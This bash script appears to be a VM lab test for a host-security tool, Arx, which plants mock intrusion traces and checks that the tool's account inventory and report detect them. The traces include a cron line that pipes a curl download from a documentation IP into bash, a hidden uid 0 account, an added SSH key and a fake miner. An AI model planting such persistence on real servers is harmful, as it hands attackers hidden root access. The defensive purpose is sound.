#!/usr/bin/env bash
# 0.1.3 · F1: `arx users` y `arx report` en una VM de verdad (Debian 13 de Lima), sobre un servidor ya «tocado» antes de
# instalar Arx. Se preparan cuentas de cada nivel y lo que un intruso deja, se instala el paquete construido con este
# árbol y se comprueba que el informe (al terminar `arx setup`, al sellar y a petición) y el inventario lo ven bien:
#   · cuentas: root y toor (uid 0), deploy (grupo docker), admin1 (sudo de todo) y ops (sudo apt) → Crítico; logger
#     (grupo adm) → Alto; alice (contraseña) y bob (una llave añadida) → Medio; rbuser (rbash) y www-data (corre un
#     servicio) → Bajo; daemon → Sin acceso;
#   · un minero de prueba inofensivo (una copia de sleep llamada xmrig, desde /tmp), una tarea de persistencia que baja y
#     ejecuta (a una dirección de documentación, no llega a nada), una llave SSH añadida y un programa suelto en
#     /usr/bin;
#   · tras sellar, una cuenta nueva con sudo: el guardián avisa (account_new_powerful) y el inventario la señala.
# Las salidas de `arx users` y `arx report` quedan en $OUT (por defecto lab-out/ junto a este árbol).
#   bash lab/users-report-lab.sh                     # crea la VM u013f1-d13 si no existe (Debian 13 en caché)
#   ARX_LIMA_VICTIM=otra-d13 bash lab/users-report-lab.sh
#   ARX_LAB_DELETE=1 bash lab/users-report-lab.sh    # y la borra al terminar
set -uo pipefail
cd "$(dirname "$0")/.."
VM=${ARX_LIMA_VICTIM:-u013f1-d13}
OUT=${ARX_LAB_OUT:-$PWD/lab-out}
ACCT=labadmin
KEY="una clave larga del laboratorio"
PASS=0; FAIL=0
mkdir -p "$OUT"
step() { printf '\n▸ %s\n' "$1"; }
pass() { echo "  ✓ $1"; PASS=$((PASS + 1)); }
fail() { echo "  ✗ $1"; FAIL=$((FAIL + 1)); }
check() { local name=$1; shift; if "$@"; then pass "$name"; else fail "$name"; fi; }
v() { limactl shell "$VM" sudo "$@"; }
vb() { limactl shell "$VM" sudo bash -c "$1"; }
# py <expresión sobre `d`> <fichero json de la VM>: evalúa en la VM y sale 0 si es verdad
py() { vb "python3 -c 'import json,sys; d=json.load(open(\"$2\")); sys.exit(0 if ($1) else 1)'"; }
cleanup() { [ "${ARX_LAB_DELETE:-0}" = 1 ] && limactl delete -f "$VM" >/dev/null 2>&1; true; }
trap cleanup EXIT

step "la VM ($VM, Debian 13)"
if ! limactl list -q 2>/dev/null | grep -qx "$VM"; then
  limactl create --name="$VM" --tty=false --cpus=2 --memory=2 --disk=10 template://debian-13 >/dev/null 2>&1 \
    || { echo "no se pudo crear la VM"; exit 2; }
fi
limactl list --format '{{.Status}}' "$VM" | grep -q Running || limactl start "$VM" >/dev/null 2>&1
check "la VM responde" v true

step "dependencias y este árbol en la VM"
vb 'export DEBIAN_FRONTEND=noninteractive; apt-get -o DPkg::Lock::Timeout=300 update -qq >/dev/null 2>&1
    apt-get -o DPkg::Lock::Timeout=300 install -y -qq nftables auditd openssh-server >/dev/null 2>&1
    systemctl enable --now auditd >/dev/null 2>&1; true'
vb "rm -rf /tmp/arxsrc && mkdir -p /tmp/arxsrc"
COPYFILE_DISABLE=1 tar --no-xattrs --no-mac-metadata -cf - src packaging 2>/dev/null | limactl shell "$VM" sudo tar xf - -C /tmp/arxsrc
check "python3 y auditd" vb "command -v python3 >/dev/null && systemctl is-active -q auditd"

step "un servidor ya tocado: cuentas de cada nivel y lo que deja un intruso (antes de instalar Arx)"
vb 'set -e
  userdel -r intruder >/dev/null 2>&1 || true   # la de una pasada anterior: tiene que nacer después del sellado
  getent group docker >/dev/null || groupadd -r docker
  # sin rangos subordinados (la imagen de Lima ya los gastó en su usuario)
  add() { id "$1" >/dev/null 2>&1 || useradd -K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0 -m -s "$2" "$1"; }
  for u in deploy admin1 ops logger alice bob; do add "$u" /bin/bash; done
  add rbuser /bin/rbash
  usermod -aG docker deploy; usermod -aG sudo admin1; usermod -aG adm logger
  echo "alice:Lab-alice-2026!" | chpasswd; echo "admin1:Lab-admin1-2026!" | chpasswd; echo "rbuser:Lab-rb-2026!" | chpasswd
  echo "ops:Lab-ops-2026!" | chpasswd; echo "logger:Lab-logger-2026!" | chpasswd
  passwd -l deploy >/dev/null; passwd -l bob >/dev/null
  echo "ops ALL=(root) NOPASSWD: /usr/bin/apt" > /etc/sudoers.d/90-lab-ops; chmod 440 /etc/sudoers.d/90-lab-ops
  grep -q "^toor:" /etc/passwd || echo "toor:x:0:0:toor:/root:/bin/bash" >> /etc/passwd
  grep -q "^toor:" /etc/shadow || echo "toor:!:20000:0:99999:7:::" >> /etc/shadow
  install -d -m 700 -o bob -g bob /home/bob/.ssh
  ssh-keygen -q -t ed25519 -N "" -C intruso -f /root/lab-intruder-key <<<y >/dev/null
  cp /root/lab-intruder-key.pub /home/bob/.ssh/authorized_keys; chown bob:bob /home/bob/.ssh/authorized_keys
  chmod 600 /home/bob/.ssh/authorized_keys
  printf "[Unit]\nDescription=lab service\n[Service]\nUser=www-data\nExecStart=/usr/bin/sleep infinity\n[Install]\nWantedBy=multi-user.target\n" \
    > /etc/systemd/system/labsvc.service
  systemctl daemon-reload; systemctl enable --now labsvc >/dev/null 2>&1
  printf "*/30 * * * * root curl -s http://198.51.100.7/x.sh | bash\n" > /etc/cron.d/lab-persist
  cp /usr/bin/true /usr/bin/lab-loose
  # un servidor que acepta contraseñas por SSH (el caso de muchos VPS): la señal «sin segundo factor»
  printf "PasswordAuthentication yes\n" > /etc/ssh/sshd_config.d/00-lab.conf; systemctl reload ssh 2>/dev/null || true
  install -d -m 755 /tmp/.x && cp /usr/bin/sleep /tmp/.x/xmrig
  systemctl stop labminer 2>/dev/null || true; systemctl reset-failed labminer 2>/dev/null || true
  # como servicio transitorio: un proceso suelto lanzado desde esta sesión moriría con ella
  systemd-run --quiet --unit=labminer --uid=alice /tmp/.x/xmrig 86400
  true'
check "el minero de prueba corre (copia de sleep llamada xmrig)" vb "pgrep -x xmrig >/dev/null"
check "las cuentas existen" vb "id deploy && id admin1 && id ops && id rbuser && grep -q ^toor: /etc/passwd >/dev/null"

step "Arx: el paquete de este árbol y arx setup desatendido (con «empezar a proteger ya»)"
vb 'systemctl disable --now arx arx-gate arx-firewall 2>/dev/null; pkill -9 -f "[a]rx.pyz" 2>/dev/null
  DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=300 purge -y -qq arx >/dev/null 2>&1
  rm -rf /etc/arx /var/lib/arx; nft delete table inet arx 2>/dev/null; systemctl daemon-reload; true'
check "paquete construido e instalado" vb "cd /tmp/arxsrc && packaging/build-deb.sh >/dev/null 2>&1 && \
    DEBIAN_FRONTEND=noninteractive dpkg -i ./dist/arx_all.deb >/dev/null 2>&1 && arx --version"
limactl shell "$VM" sudo bash -c "umask 077; cat > /root/answers.json" <<JSON
{"lang": "es", "admin_name": "$ACCT", "admin_key": "$KEY", "require_key": false, "baseline_days": 1, "tier": "core",
 "min_sev": "high", "ip_response": "block", "start_now": "y"}
JSON
vb "arx setup --answers /root/answers.json > /root/setup.out 2>&1; rm -f /root/answers.json"
v cat /root/setup.out > "$OUT/setup.txt"
check "arx setup termina con el informe" grep -q "Informe de Arx" "$OUT/setup.txt"
check "y el informe ve el minero" grep -q "xmrig" "$OUT/setup.txt"
check "el informe de la instalación quedó guardado" py 'd["moment"] == "setup"' /var/lib/arx/report.json

step "arx users (inventario) y arx users --json"
v env ARX_COLOR=never arx users > "$OUT/users.txt" 2>&1
vb "arx users --json > /tmp/users.json 2>/dev/null"
v cat /tmp/users.json > "$OUT/users.json"
cat "$OUT/users.txt"
# alice corre el minero: el guardián confirma la intrusión y bloquea su contraseña (le queda el proceso: nivel 1)
check "alice: nivel 2, o 1 si el guardián ya la bloqueó por el minero" \
    py '{a["name"]: a["level"] for a in d}["alice"] in (1, 2)' /tmp/users.json
for pair in root:4 toor:4 deploy:4 admin1:4 ops:4 logger:3 bob:2 rbuser:1 www-data:1 daemon:0; do
  name=${pair%%:*}; lvl=${pair##*:}
  check "$name: nivel $lvl" py "{a[\"name\"]: a[\"level\"] for a in d}[\"$name\"] == $lvl" /tmp/users.json
done
check "deploy, por el grupo docker" py 'next(a for a in d if a["name"] == "deploy")["paths"][0]["code"] == "group_docker"' /tmp/users.json
check "ops, por sudo del gestor de paquetes (Crítico: con apt se llega a root)" py 'next(a for a in d if a["name"] == "ops")["paths"][0]["code"] == "sudo_packages"' /tmp/users.json
check "admin1, por sudo de todo (grupo sudo)" py 'next(a for a in d if a["name"] == "admin1")["paths"][0]["code"] == "sudo_all"' /tmp/users.json
check "www-data corre su servicio" py 'next(a for a in d if a["name"] == "www-data")["paths"][0]["code"] == "service"' /tmp/users.json
check "bob: la llave añadida es una señal" py '"keys_recent" in [s["code"] for s in next(a for a in d if a["name"] == "bob")["signals"]]' /tmp/users.json
check "toor: uid 0 que no es root" py '"uid0_other" in [s["code"] for s in next(a for a in d if a["name"] == "toor")["signals"]]' /tmp/users.json
check "alice: relacionada con el minero que corre como ella" py '"related" in [s["code"] for s in next(a for a in d if a["name"] == "alice")["signals"]]' /tmp/users.json
check "ningún hash ni llave en la salida" sh -c "! grep -qF -e 'AAAAC3Nza' -e '\$6\$' -e '\$y\$' '$OUT/users.json'"

step "arx report (terminal, Markdown, JSON y PDF)"
check "el guardián ya confirmó la intrusión de la cuenta que corre el minero" \
    vb "for i in \$(seq 60); do grep -q 'finding_kind.: .intrusion.*alice' /var/lib/arx/incidents.jsonl 2>/dev/null && exit 0; sleep 2; done; exit 1"
v env ARX_COLOR=never arx report --no-ai > "$OUT/report.txt" 2>&1
cat "$OUT/report.txt"
v arx report --no-ai --format json -o /root/report.json >/dev/null 2>&1
v arx report --no-ai --format md -o /root/report.md >/dev/null 2>&1
v arx report --no-ai --format pdf -o /root/report.pdf >/dev/null 2>&1
v cat /root/report.md > "$OUT/report.md"
limactl shell "$VM" sudo cat /root/report.pdf > "$OUT/report.pdf"
check "intrusiones: lo que el guardián confirmó y contuvo (la cuenta del minero)" py 'any("alice" in f["title"] for s in d["sections"] if s["id"] == "intrusions" for f in s["findings"])' /root/report.json
check "mineros: el de prueba" py 'any("xmrig" in f["title"] for s in d["sections"] if s["id"] == "miners" for f in s["findings"])' /root/report.json
check "puertas traseras: la tarea que baja y ejecuta" py 'any("lab-persist" in f["title"] for s in d["sections"] if s["id"] == "backdoors" for f in s["findings"])' /root/report.json
check "puertas traseras: la cuenta con uid 0" py 'any("toor" in f["title"] for s in d["sections"] if s["id"] == "backdoors" for f in s["findings"])' /root/report.json
check "puertas traseras: la llave añadida" py 'any("authorized_keys" in f["title"] for s in d["sections"] if s["id"] == "backdoors" for f in s["findings"])' /root/report.json
check "ficheros sin paquete: /usr/bin/lab-loose (con su sha256)" py 'any(f["evidence"].get("file") == "/usr/bin/lab-loose" and len(f["evidence"].get("sha256", "")) == 64 for s in d["sections"] if s["id"] == "unpackaged" for f in s["findings"])' /root/report.json
check "fuera de /usr/local, solo sale suelto lo que se dejó (ningún fichero de un paquete)" py 'not [f for s in d["sections"] if s["id"] == "unpackaged" for f in s["findings"] if f["sev"] != "low" and f["evidence"].get("file") != "/usr/bin/lab-loose"]' /root/report.json
check "puertos: sshd en la lista, con su paquete" py 'any(p["program"] == "sshd" and p["package"] for p in d["ports"])' /root/report.json
check "cuentas: el resumen por nivel" py 'd["accounts"]["total"] > 10 and d["accounts"]["by_level"]["4"] >= 4' /root/report.json
check "cada hallazgo con evidencia, certeza y qué hacer" py 'all(f["certainty"] in ("high", "medium", "low") and f["todo"] for s in d["sections"] for f in s["findings"])' /root/report.json
check "lo limpio dice qué se miró" py 'all(c["checked"] for c in d["clean"])' /root/report.json
check "el PDF es un PDF" bash -c "head -c 8 '$OUT/report.pdf' | grep -q '%PDF-1.4'"
check "el fichero pedido es 0600" vb "test \"\$(stat -c %a /root/report.pdf)\" = 600"
check "Markdown con sus secciones" grep -q "^## Mineros" "$OUT/report.md"

step "sellar la línea base: el informe otra vez, ya con lo aprendido, y la foto de las cuentas"
vb "arx learn >/dev/null 2>&1; arx learn --seal > /root/seal.out 2>&1"
v cat /root/seal.out > "$OUT/seal.txt"
check "al sellar sale el informe" grep -q "Informe tras sellar" "$OUT/seal.txt"
check "el último informe es el del sellado" py 'd["moment"] == "seal"' /var/lib/arx/report.json
check "la foto de las cuentas al sellar" py '"deploy" in d["sealed"] and d["sealed"]["deploy"]["power_groups"] == ["docker"]' /var/lib/arx/users-known.json

step "después de sellar, una cuenta nueva con sudo: el guardián avisa y el inventario la señala"
check "el guardián está en marcha" vb "systemctl is-active -q arx"
vb "id intruder >/dev/null 2>&1 || useradd -K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0 -m -s /bin/bash intruder; usermod -aG sudo intruder
    echo 'intruder:Lab-intruder-2026!' | chpasswd"
check "el guardián avisa de la cuenta nueva de nivel 4 (account_new_powerful)" \
    vb "for i in \$(seq 90); do grep -q account_new_powerful /var/lib/arx/incidents.jsonl 2>/dev/null && exit 0; sleep 2; done; exit 1"
v env ARX_COLOR=never arx users > "$OUT/users-after-seal.txt" 2>&1
vb "arx users --json > /tmp/u2.json 2>/dev/null"
v cat /tmp/u2.json > "$OUT/users-after-seal.json"
check "intruder: Crítico, cuenta nueva desde el sellado" py 'next(a for a in d if a["name"] == "intruder")["level"] == 4 and "new_account" in [s["code"] for s in next(a for a in d if a["name"] == "intruder")["signals"]]' /tmp/u2.json
check "y sin segundo factor con contraseña por SSH" py '"password_no_2fa" in [s["code"] for s in next(a for a in d if a["name"] == "intruder")["signals"]]' /tmp/u2.json
v env ARX_COLOR=never arx users explain intruder --no-ai > "$OUT/explain-intruder.txt" 2>&1
check "arx users explain (plantilla)" grep -q "Recomendación" "$OUT/explain-intruder.txt"
grep -A4 "intruder ·" "$OUT/users-after-seal.txt" | head -5
v env ARX_COLOR=never arx report --no-ai > "$OUT/report-after-seal.txt" 2>&1

step "resultado"
echo "  $PASS ✓ · $FAIL ✗   (salidas en $OUT)"
[ "$FAIL" -eq 0 ]
